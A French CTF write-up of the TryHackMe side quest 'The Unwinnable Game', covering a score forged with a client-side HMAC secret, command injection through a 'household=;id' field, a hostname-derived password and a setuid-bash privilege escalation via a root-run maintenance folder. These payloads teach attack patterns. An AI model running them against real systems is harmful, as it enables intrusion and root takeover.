---
title: "THM The Unwinnable Game — cinq flags et un secret côté client"
date: 2026-12-10 00:30:00 +0100
categories: [CTF, TryHackMe]
tags: [thm, linux, web, hmac, command-injection, password-derivation, cron, privilege-escalation]
author: k3u5
description: "Side quest The Unwinnable Game : un score signé avec un secret présent dans le JavaScript, une injection de commande, un mot de passe dérivé du hostname et un runner root exécutant des scripts non contrôlés."
permalink: /posts/thm-the-unwinnable-game/
---

## Présentation du challenge

| Information | Détail |
|---|---|
| Plateforme | TryHackMe (Advent of Code 2026, side quest) |
| Système | Linux (Ubuntu 24.04) |
| Catégorie | Web, puis élévation de privilèges |
| Objectifs | **5 flags** (scoreboard, user, énumération, operator, root) |

Comme son nom l'indique, le jeu proposé par ce challenge ne se gagne pas en jouant. Il se gagne
en lisant le code. C'est une machine à plusieurs flags, chacun correspondant à une étape de la
chaîne.

## 1. Reconnaissance

```text
22/tcp     open  ssh    OpenSSH 9.6p1 Ubuntu 3ubuntu13.5
31337/tcp  open  http   Werkzeug 3.1.9, Python 3.12.3
```

Un piège classique : le `ping` renvoie 100 % de perte (ICMP filtré), alors que TCP répond avec
un TTL de 62. La machine est bien vivante. Il n'y a ni 80, ni 443, ni 445 : la porte d'entrée est
le port **31337**, ce qui a été contre-intuitif de prime abord.

Le site s'appelle **« Cypher Creek Ransom Portal »**.

## 2. Énumération

L'application est un petit jeu de plateforme (« Bandit Yeti ») avec une page `/vault`. Le code
côté client est le vrai sujet :

```text
/static/game.js     -> logique du jeu et signature des scores
/static/vault.js    -> appels à l'API de récupération
POST /api/score     -> soumission d'un score signé
POST /api/recover   -> fonction de « récupération de foyer »
```

Le serveur ne propose rien d'autre. Toute la surface est là.

## 3. Exploitation — quatre étapes avant root

### Étape 1 : forger un score (flag du vault)

Le JavaScript contient la clé de signature des scores :

```js
const SCORE_SECRET = "[CLÉ MASQUÉE]";   // clé lue dans le JavaScript livré au client
function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  return fetch("/api/score", { method: "POST",
    body: JSON.stringify({ score: finalScore, sig }) });
}
```

Le serveur ne vérifie **que la signature** — pas la cohérence du score avec une partie réelle.
Avec le secret extrait du JS, un score arbitraire devient valide :

```python
# exploit/forge_score.py — principe
score = 999999
sig = hmac.new(secret.encode(), str(score).encode(), hashlib.sha256).hexdigest()
requests.post(f"{base}/api/score", json={"score": score, "sig": sig})
# -> 200 {"won": true}
```

La page `/vault` livre alors le premier flag. C'est le schéma classique de l'**anti-triche côté
client** : si le secret est chez le client, il n'y a pas de secret.

### Étape 2 : injection de commande (flag user)

L'endpoint `/api/recover` reçoit un champ `household` et renvoie `{output}` — la sortie d'un
processus système :

```bash
curl -s -X POST http://<cible>/api/recover -d 'household=;id'
# uid=1001(relay)
```

Le paramètre est concaténé dans une commande shell. La sortie confirme le compte `relay`, dont le
flag se lit dans `/home/relay/user.txt`.

### Étape 3 : un flag dans un artefact applicatif

Un fichier laissé sur le système, `/opt/cypher-stream/flag_enum.txt`, contient un troisième flag.
C'est typiquement l'indice « d'énumération » de ce genre de side quest : un élément oublié dans
l'arborescence, qui récompense l'exploration.

### Étape 4 : mot de passe dérivé (compte operator)

Le mot de passe du compte `operator` n'est pas stocké, il est **calculé** :

```text
sha256(hostname + "[SEL]")[:16]     ->  mot de passe de operator
```

Le hostname de la cible (`tryhackme-2404`) est lisible trivialement. Le mot de passe dérivé
permet un `su operator`, puis la lecture de `/home/operator/operator.txt`.

Leçon : **une dérivation déterministe n'est pas un stockage sûr**. Si l'entrée est publique, le
mot de passe l'est aussi.

## 4. Élévation de privilèges — le runner root

Dernière étape, la plus intéressante : un script `relay-maintenance-runner.py` exécute **en root**
les scripts déposés dans `/home/operator/maintenance/`.

```bash
# en tant que operator
cat > /home/operator/maintenance/x.sh <<'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
SH
chmod +x /home/operator/maintenance/x.sh
# attente de l'exécution par le runner
/tmp/rootbash -p -c 'cat /root/root.txt'
```

```text
euid=0(root)
```

C'est un motif extrêmement fréquent : un répertoire de travaux surveillé par un processus
privilégié, dont le contenu n'est ni validé ni exécuté sous un compte restreint.

## 5. Difficultés et fausses pistes

- **Confusion initiale sur la cible** : le `ping` muet et l'absence des ports 80/443/445 laissaient
  croire à une machine hors service. C'est le scan complet qui a trouvé 31337.
- Des write-ups publics décrivaient ce challenge comme « un mot de passe et un job root, sans
  flags » : l'instance utilisée ici en comptait cinq. **Ne pas se fier à un write-up pour le
  décompte des objectifs.**
- Les étapes 3 et 4 ne disposent pas de transcript de session archivé : elles sont documentées et
  cohérentes, mais seuls le script de forge de score et les sorties de l'injection sont conservés.

## 6. Récupération des objectifs

| Objectif | Emplacement | Statut |
|---|---|---|
| flag scoreboard | page `/vault` | obtenu |
| flag user | `/home/relay/user.txt` | obtenu |
| flag énumération | `/opt/cypher-stream/flag_enum.txt` | obtenu |
| flag operator | `/home/operator/operator.txt` | obtenu |
| flag root | `/root/root.txt` | obtenu (`euid=0(root)`) |

Valeurs masquées : `[FLAG MASQUÉE]` (×5).

## 7. Ce que j'ai appris

1. **Un secret dans le JavaScript n'est pas un secret.** Signature de score, token anti-rejeu,
   clé d'API : si le client peut le lire, il peut le rejouer.
2. **Une dérivation de mot de passe n'est sûre que si l'entrée est secrète.**
3. **Les répertoires de maintenance sont une surface de privilèges** : tout dossier qu'un
   processus root exécute est un point d'injection.
4. **Compter les flags sur l'instance**, pas dans un write-up.

## 8. Références

- OWASP — Client-side security controls
- HMAC-SHA256 : usage et limites d'une clé côté client
- Motifs d'escalade par répertoire de jobs privilégié

---

*Rédigé par k3u5 — recherche en cybersécurité et write-ups CTF.*
